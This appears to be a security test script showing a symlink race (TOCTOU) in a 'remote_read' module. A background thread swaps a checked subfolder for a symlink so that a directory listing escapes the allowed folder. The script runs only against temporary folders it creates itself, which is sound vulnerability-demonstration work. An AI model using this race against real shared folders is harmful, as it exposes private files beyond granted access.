"""TOCTOU in remote_read: the path is resolved and checked, then opened by name. Someone who can write inside an
allowed folder (e.g. a group-writable shared /data/models) swaps a checked subfolder for a symlink between the check
and the scandir: the listing is of a folder outside the allowed ones. Run in-process here (same code as on the
remote), with a racing swapper thread."""
import os, sys, tempfile, threading, time
from pathlib import Path
sys.path.insert(0, os.environ["R"])
from testbed import remote_read
base = Path(tempfile.mkdtemp(prefix="bh-b17-"))
allowed = base / "models"; allowed.mkdir()
outside = base / "private"; outside.mkdir(); (outside / "SECRET-NOTES.txt").write_text("x")
sub = allowed / "sub"
stop = False
def swapper():
    while not stop:
        try:
            if sub.is_symlink(): sub.unlink(); sub.mkdir()
            else: sub.rmdir(); sub.symlink_to(outside)
        except OSError: pass
sub.mkdir(); threading.Thread(target=swapper, daemon=True).start()
hits, tries = 0, 0
deadline = time.time() + 5
while time.time() < deadline:
    tries += 1
    try:
        path = remote_read.real(str(sub))
    except OSError:
        continue
    if not remote_read.inside(path, [remote_read.real(str(allowed))]):
        continue
    try:
        names = [e["name"] for e in remote_read.list_folder(path)["entries"]]
    except OSError:
        continue
    if "SECRET-NOTES.txt" in names:
        hits += 1
stop = True
print(f"listed the outside folder through a checked path {hits} times in {tries} tries")
